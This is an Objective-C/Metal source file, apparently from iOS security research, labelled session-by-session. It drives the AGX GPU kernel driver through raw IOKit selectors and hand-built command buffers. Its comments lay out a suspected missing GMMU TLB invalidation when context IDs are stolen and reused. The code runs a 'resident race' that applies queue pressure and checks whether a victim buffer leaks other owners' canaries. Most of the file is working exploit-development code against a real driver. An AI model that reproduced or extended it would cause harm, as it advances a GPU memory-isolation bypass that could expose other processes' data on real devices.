// signal_steal — Path B decisive experiment using a PROVEN-CLEAN GPU command.
//
// Why this probe exists:
//   Session 15 proved (offline, byte-level) that the steal path
//   ep11 REMOVE_CTX_ID -> ep10 SET_CTX_ID issues ZERO GMMU TLB invalidation.
//   The remaining gap was "we need a GPU access that actually EXECUTES on a raw
//   connection". Metal AGXCL replay is dead (private rid tables). BUT Session 8/9
//   already proved a hand-built type 1 SignalEvent DOES execute on a raw connection
//   (MTLSharedEvent.signaledValue reached 42/777/888). That command touches no
//   Metal rid at all — it is the clean executable primitive we needed.
//
// Design:
//   Each of 64 raw connections submits ONE SignalEvent (clean, no fault expected).
//   Each connection owns its own MTLSharedEvent, so success is directly observable
//   from userspace via signaledValue — no syslog, no KRW, no GPU fault needed.
//
//   Two phases:
//     P1 (control): 1 connection, SignalEvent -> expect signaled + recoveryCount delta 0.
//     P2 (steal)  : 63 connections each SignalEvent (clean occupancy, refcount drops
//                   on completion instead of via GPU restart), then the 64th (thief)
//                   SignalEvent. Compare:
//                     - does the 64th still signal?  (steal happened, still functional)
//                     - recoveryCount delta         (clean vs fault occupancy)
//                     - victim's event still usable afterwards?
//
//   This replaces O1's 63 GPU restarts with 63 CLEAN completions, which preserves
//   GMMU/TLB state — exactly what the stale-translation hypothesis needs.
//
// Hard constraints: pure userspace, no KRW, never resubmit a victim GART,
// background queue + _exit(0), device stays 24A437.

#import <Metal/Metal.h>
#import <IOKit/IOKitLib.h>
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <unistd.h>
#include <stdarg.h>
#include <mach/mach.h>
#include <time.h>

static double nowUs(void){ struct timespec ts; clock_gettime(CLOCK_MONOTONIC,&ts); return ts.tv_sec*1e6+ts.tv_nsec/1e3; }

static FILE* lf = NULL;
static void logline(const char* fmt, ...) {
    char buf[2048]; va_list ap; va_start(ap, fmt); vsnprintf(buf, sizeof(buf), fmt, ap); va_end(ap);
    fprintf(stderr, "%s", buf);
    if (lf) { fprintf(lf, "%s", buf); fflush(lf); }
}

// Userspace GPU-restart oracle (works over network pairing, unlike idevicesyslog).
static uint64_t readRecoveryCount(void) {
    io_service_t acc = IOServiceGetMatchingService(kIOMainPortDefault, IOServiceMatching("AGXAcceleratorG18P"));
    if (!acc) return UINT64_MAX;
    uint64_t val = UINT64_MAX;
    CFTypeRef v = IORegistryEntryCreateCFProperty(acc, CFSTR("PerformanceStatistics"), kCFAllocatorDefault, 0);
    if (v) {
        NSDictionary* d = (__bridge_transfer NSDictionary*)v;
        NSNumber* n = d[@"recoveryCount"];
        if (n) val = n.unsignedLongLongValue;
    }
    IOObjectRelease(acc);
    return val;
}

struct RawConn {
    io_connect_t c;
    uint64_t qid;
    uint32_t ridA, ridB;
    uint64_t vaA, vaB;
};

static int openRaw(io_service_t svc, RawConn* rc) {
    memset(rc, 0, sizeof(*rc));
    if (IOServiceOpen(svc, mach_task_self(), 1, &rc->c) != KERN_SUCCESS) return -1;
    uint8_t qIn[0x410] = {0}, qOut[16] = {0}; size_t qOutSz = 16;
    IOConnectCallMethod(rc->c, 6, NULL, 0, qIn, 0x410, NULL, NULL, qOut, &qOutSz);
    rc->qid = *(uint64_t*)qOut;
    uint64_t nsIn[2] = {0x100, 0x28}; uint8_t nOut[16] = {0}; size_t nOutSz = 16;
    IOConnectCallMethod(rc->c, 14, nsIn, 2, NULL, 0, NULL, NULL, nOut, &nOutSz);
    uint64_t nqId = *(uint32_t*)(nOut + 8);
    uint64_t bIn[2] = {rc->qid, nqId};
    IOConnectCallMethod(rc->c, 24, bIn, 2, NULL, 0, NULL, NULL, NULL, NULL);
    uint64_t in2[2] = {1, 0x10000}; uint8_t oA[16] = {0}, oB[16] = {0}; size_t sA = 16, sB = 16;
    IOConnectCallMethod(rc->c, 12, in2, 2, NULL, 0, NULL, NULL, oA, &sA);
    IOConnectCallMethod(rc->c, 12, in2, 2, NULL, 0, NULL, NULL, oB, &sB);
    rc->vaA = *(uint64_t*)oA; rc->ridA = *(uint32_t*)(oA + 12);
    rc->vaB = *(uint64_t*)oB; rc->ridB = *(uint32_t*)(oB + 12);
    return 0;
}

// PROVEN recipe (Session 8/9): type 1 segment directory + 24-byte SignalEvent.
//   shA: {u32 op=3, u32 size=0x18, u32 eventPort, pad, u64 value}
//   shB: {+8 count=1, +0xc ctrl=0xc0000001, +0x10 start=0, +0x14 end=0x18}
static uint64_t submitSignal(RawConn* rc, uint32_t evPort, uint64_t value) {
    memset((void*)rc->vaA, 0, 0x1000);
    memset((void*)rc->vaB, 0, 0x1000);
    uint8_t* a = (uint8_t*)rc->vaA;
    *(uint32_t*)(a + 0)  = 3;
    *(uint32_t*)(a + 4)  = 0x18;
    *(uint32_t*)(a + 8)  = evPort;
    *(uint64_t*)(a + 16) = value;
    uint8_t* b = (uint8_t*)rc->vaB;
    *(uint32_t*)(b + 8)    = 1;
    *(uint32_t*)(b + 12)   = 0xc0000001;
    *(uint32_t*)(b + 0x10) = 0;
    *(uint32_t*)(b + 0x14) = 0x18;
    uint8_t rec[0x40] = {0};
    *(uint32_t*)rec = rc->ridA; *(uint32_t*)(rec + 4) = rc->ridB;
    uint64_t si[4] = {rc->qid, 0, 1, 0x40}; uint64_t so[1] = {0}; uint32_t soc = 1;
    IOConnectCallMethod(rc->c, 25, si, 4, rec, 0x40, so, &soc, NULL, NULL);
    return so[0];
}


// First-principles reframe (Session 19):
//   Occupancy comes from DESCRIPTOR/QUEUE creation + pool_alloc.
//   Cleanliness comes from the COMMAND CONTENT being valid.
//   These are ORTHOGONAL. The A15 event-wait command was only a CARRIER whose
//   virtue was "completion controlled from userspace" — not the number 65540.
//
//   Offline evidence on G18P: the pool_alloc caller 0x84cc1f8 takes its type
//   argument from obj+0x984 (a QUEUE-TYPE index used to index device+0x11790),
//   and obj has +0xb88/+0xc10/+0xc5c fields => obj is a COMMAND QUEUE, not a
//   per-command descriptor. The gate obj+0x1d9 is a capability bit copied at
//   queue creation from another object's +0x25d. It writes the ctx to obj+0x154.
//   AGXBlockFence (0x84eabd8 / 0x84ead00) READS +0x154 but never allocates it.
//
//   => Session 16's "SignalEvent does not occupy a slot" was measured on the
//      WRONG function (the fence prepare). The slot is a QUEUE-level resource
//      allocated on the submit path, independent of command content.
//
//   Therefore: N queues, each submitting ONE proven-clean SignalEvent, should
//   occupy N slots with zero GPU restarts. No wait command needed at all.
//
// Test:
//   A) 1 queue, 1 SignalEvent  -> baseline (clean, and does it allocate?)
//   B) N queues on ONE connection, each 1 SignalEvent -> queue-level occupancy
//   C) N connections x 1 queue each, 1 SignalEvent    -> connection-level
//   Verdict signals: recoveryCount delta (must be 0), signaledValue (must
//   advance), and submit latency (first-submit-on-a-fresh-queue should be
//   measurably slower if it allocates a ctx; later ones fast).


// RESIDENT_RACE — Session 20.
//
// First-principles decision (no user choice needed): occupancy is a MEANS,
// the cross-owner race is the GOAL. Two known contaminants must be removed
// before any negative result can be trusted:
//
//   (1) RESIDENCY EVICTION (learned from public work, and CONFIRMED absent from
//       our own code): every probe so far never calls sel 11 at all, and the
//       raw-GVA compute reader bypasses Metal residency tracking. AGX's
//       background evictor unmaps idle fixed-GVA resources within seconds, so
//       GPU reads return 0 while CPU backing is intact. That masquerades as
//       "cross-owner access failed" => our PHYS_JUDGE hits=0/64 may be a FALSE
//       NEGATIVE. Fix: hold residency through a REAL Metal resource + real
//       Metal commits, and re-verify the baseline before every round.
//
//   (2) GPU FAULT CONTAMINATION: Metal AGXCL block replay faults every time
//       (Session 16 oracle, delta=1), destroying GMMU/TLB state. Fix: apply
//       pressure with the PROVEN-CLEAN bulk primitive from Session 19
//       (N queues x SignalEvent, 512/512 clean, zero restarts).
//
// Design: use ordinary Metal buffers (not raw fixed GVA) so residency is
// tracked by Metal itself. A victim buffer holds a canary. Many external
// connections apply clean queue pressure. Between rounds we run a real Metal
// compute pass that reads the victim buffer, and we ALWAYS first re-verify a
// control read of our own buffer. Only rounds with a verified-good baseline
// count. We report cross-owner hits AND baseline validity separately, so a
// zero-hit result can be distinguished from an evicted/invalid measurement.

static id<MTLDevice> gDev;
static id<MTLCommandQueue> gMQ;
static id<MTLComputePipelineState> gPSO;

static int setupMetal(void) {
    gDev = MTLCreateSystemDefaultDevice();
    if (!gDev) return -1;
    gMQ = [gDev newCommandQueue];
    if (!gMQ) return -1;
    // kernel: out[i] = in[i]  (plain copy, so a cross-owner hit shows up as
    // someone else's canary instead of ours)
    NSString* src = @"#include <metal_stdlib>\nusing namespace metal;\n"
                     "kernel void cp(device const uint* in [[buffer(0)]],\n"
                     "               device uint* out [[buffer(1)]],\n"
                     "               uint gid [[thread_position_in_grid]]) {\n"
                     "  out[gid] = in[gid];\n}\n";
    NSError* err = nil;
    id<MTLLibrary> lib = [gDev newLibraryWithSource:src options:nil error:&err];
    if (!lib) { logline("Metal lib err=%s\n", err.description.UTF8String); return -1; }
    id<MTLFunction> fn = [lib newFunctionWithName:@"cp"];
    if (!fn) return -1;
    gPSO = [gDev newComputePipelineStateWithFunction:fn error:&err];
    if (!gPSO) { logline("PSO err=%s\n", err.description.UTF8String); return -1; }
    return 0;
}

// Real Metal compute copy: reads src buffer into dst buffer. Metal tracks
// residency for both, so no eviction ambiguity.
static int metalCopy(id<MTLBuffer> srcB, id<MTLBuffer> dstB, NSUInteger n) {
    id<MTLCommandBuffer> cb = [gMQ commandBuffer];
    if (!cb) return -1;
    id<MTLComputeCommandEncoder> en = [cb computeCommandEncoder];
    if (!en) return -1;
    [en setComputePipelineState:gPSO];
    [en setBuffer:srcB offset:0 atIndex:0];
    [en setBuffer:dstB offset:0 atIndex:1];
    NSUInteger tg = MIN((NSUInteger)64, n);
    [en dispatchThreads:MTLSizeMake(n,1,1) threadsPerThreadgroup:MTLSizeMake(tg,1,1)];
    [en endEncoding];
    [cb commit];
    [cb waitUntilCompleted];
    return (cb.status == MTLCommandBufferStatusCompleted) ? 0 : -1;
}

static void run(void) {
    NSString *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    lf=fopen([[docs stringByAppendingPathComponent:@"resident_race.log"] UTF8String],"w");
    logline("RESIDENT_RACE begin — Metal-tracked residency + clean queue pressure\n");
    if (setupMetal()!=0) { logline("Metal setup FAILED\n"); fclose(lf); _exit(1); }
    io_service_t svc=IOServiceGetMatchingService(kIOMainPortDefault,IOServiceMatching("AGXAcceleratorG18P"));
    if(!svc){logline("no svc\n");fclose(lf);_exit(1);}
    uint64_t r0=readRecoveryCount();
    logline("recovery baseline=%llu\n",(unsigned long long)r0);

    const NSUInteger N = 1024;               // uints
    const size_t BYTES = N*sizeof(uint32_t);
    const uint32_t MINE = 0xAAAA0000u;

    // victim (ours) + destination, both ordinary Metal buffers => residency tracked
    id<MTLBuffer> victim=[gDev newBufferWithLength:BYTES options:MTLResourceStorageModeShared];
    id<MTLBuffer> dst   =[gDev newBufferWithLength:BYTES options:MTLResourceStorageModeShared];
    if(!victim||!dst){logline("buffer alloc fail\n");fclose(lf);_exit(1);}
    uint32_t* vp=(uint32_t*)victim.contents;
    uint32_t* dp=(uint32_t*)dst.contents;
    for(NSUInteger i=0;i<N;i++) vp[i]=MINE|i;

    // warm up: establish residency via a real commit and verify baseline
    memset(dp,0,BYTES);
    int warm=metalCopy(victim,dst,N);
    int warmOK = (warm==0 && dp[0]==(MINE|0) && dp[N-1]==(MINE|(uint32_t)(N-1)));
    logline("WARMUP metalCopy=%d baselineValid=%d dst[0]=%08x dst[last]=%08x\n",
            warm,warmOK,dp[0],dp[N-1]);
    if(!warmOK){logline("WARMUP FAILED — cannot trust any later negative. Abort.\n");fclose(lf);_exit(2);}

    // external pressure connections: each owns its own buffer with a distinct
    // canary, and applies CLEAN queue pressure (Session 19 primitive).
    const int NC=32;
    static RawConn cs[NC];
    static id<MTLSharedEvent> evs[NC];
    static id<MTLBuffer> extB[NC];
    int opened=0;
    for(int j=0;j<NC;j++){
        if(openRaw(svc,&cs[j])!=0) continue;
        evs[j]=[gDev newSharedEvent];
        extB[j]=[gDev newBufferWithLength:BYTES options:MTLResourceStorageModeShared];
        if(!extB[j]) continue;
        uint32_t* ep=(uint32_t*)extB[j].contents;
        for(NSUInteger i=0;i<N;i++) ep[i]=0xB0000000u|(uint32_t)(j*0x100);
        opened++;
    }
    logline("external pressure conns=%d (each with own canary buffer)\n",opened);

    const int ROUNDS=40;
    int validRounds=0, hits=0, extReads=0, zeroReads=0, otherReads=0, cleanSubmits=0, badSubmits=0;
    uint64_t rp0=readRecoveryCount();
    for(int r=0;r<ROUNDS;r++){
        // 1) re-verify OUR baseline first (guards against eviction false negatives)
        memset(dp,0,BYTES);
        if(metalCopy(victim,dst,N)!=0){ logline("r%d baseline copy failed\n",r); continue; }
        int baseOK=1;
        for(NSUInteger i=0;i<N;i++) if(dp[i]!=(MINE|(uint32_t)i)){baseOK=0;break;}
        if(!baseOK){
            int z=0; for(NSUInteger i=0;i<N;i++) if(dp[i]==0) z++;
            logline("r%d BASELINE INVALID (zeros=%d/%lu) — round discarded, not counted as negative\n",r,z,(unsigned long)N);
            continue;
        }
        validRounds++;

        // 2) apply CLEAN pressure: each external conn submits SignalEvent on a
        //    fresh queue, and also runs a real Metal copy of its own buffer so
        //    its pages stay resident and its GART is actively used.
        for(int j=0;j<opened;j++){
            uint8_t qIn[0x410]={0},qOut[16]={0}; size_t qSz=16;
            kern_return_t kq=IOConnectCallMethod(cs[j].c,6,NULL,0,qIn,0x410,NULL,NULL,qOut,&qSz);
            uint64_t qid=*(uint64_t*)qOut;
            if(kq==KERN_SUCCESS&&qid){
                uint64_t nsIn[2]={0x100,0x28}; uint8_t nOut[16]={0}; size_t nSz=16;
                IOConnectCallMethod(cs[j].c,14,nsIn,2,NULL,0,NULL,NULL,nOut,&nSz);
                uint64_t nqid=*(uint32_t*)(nOut+8);
                uint64_t bIn[2]={qid,nqid};
                IOConnectCallMethod(cs[j].c,24,bIn,2,NULL,0,NULL,NULL,NULL,NULL);
                RawConn tmp=cs[j]; tmp.qid=qid;
                uint32_t p=*(uint32_t*)((char*)(__bridge void*)evs[j]+8);
                uint64_t st=submitSignal(&tmp,p,9000+r*100+j);
                if(st==0) cleanSubmits++; else badSubmits++;
            }
            // keep external pages resident via real Metal work
            metalCopy(extB[j],dst,N);
        }

        // 3) measure: read OUR victim again under pressure
        memset(dp,0,BYTES);
        if(metalCopy(victim,dst,N)!=0) continue;
        int mine=0,ext=0,zero=0,other=0;
        for(NSUInteger i=0;i<N;i++){
            uint32_t v=dp[i];
            if(v==(MINE|(uint32_t)i)) mine++;
            else if(v==0) zero++;
            else if((v&0xFF000000u)==0xB0000000u) ext++;
            else other++;
        }
        hits+=ext; extReads+=ext; zeroReads+=zero; otherReads+=other;
        if(ext||other) logline("r%d ANOMALY mine=%d ext=%d zero=%d other=%d first=%08x\n",r,mine,ext,zero,other,dp[0]);
        usleep(4000);
    }
    uint64_t rp1=readRecoveryCount();
    logline("RESULT validRounds=%d/%d cleanSubmits=%d badSubmits=%d\n",validRounds,ROUNDS,cleanSubmits,badSubmits);
    logline("RESULT crossOwnerHits=%d zeroReads=%d otherReads=%d pressureRecDelta=%lld\n",
            hits,zeroReads,otherReads,(long long)(rp1-rp0));
    // verify external canaries were never dirtied by us
    int extAlive=0;
    for(int j=0;j<opened;j++){
        if(!extB[j]) continue;
        uint32_t* ep=(uint32_t*)extB[j].contents;
        int ok=1; for(NSUInteger i=0;i<N;i++) if(ep[i]!=(0xB0000000u|(uint32_t)(j*0x100))){ok=0;break;}
        if(ok) extAlive++;
    }
    logline("RESULT externalCanariesIntact=%d/%d\n",extAlive,opened);
    uint64_t rZ=readRecoveryCount();
    logline("FINAL recovery=%llu totalDelta=%lld\n",(unsigned long long)rZ,(long long)(rZ-r0));
    logline("RESIDENT_RACE done\n");
    fclose(lf);_exit(0);
}
int main(void){@autoreleasepool{dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED,0),^{run();});dispatch_main();}return 0;}
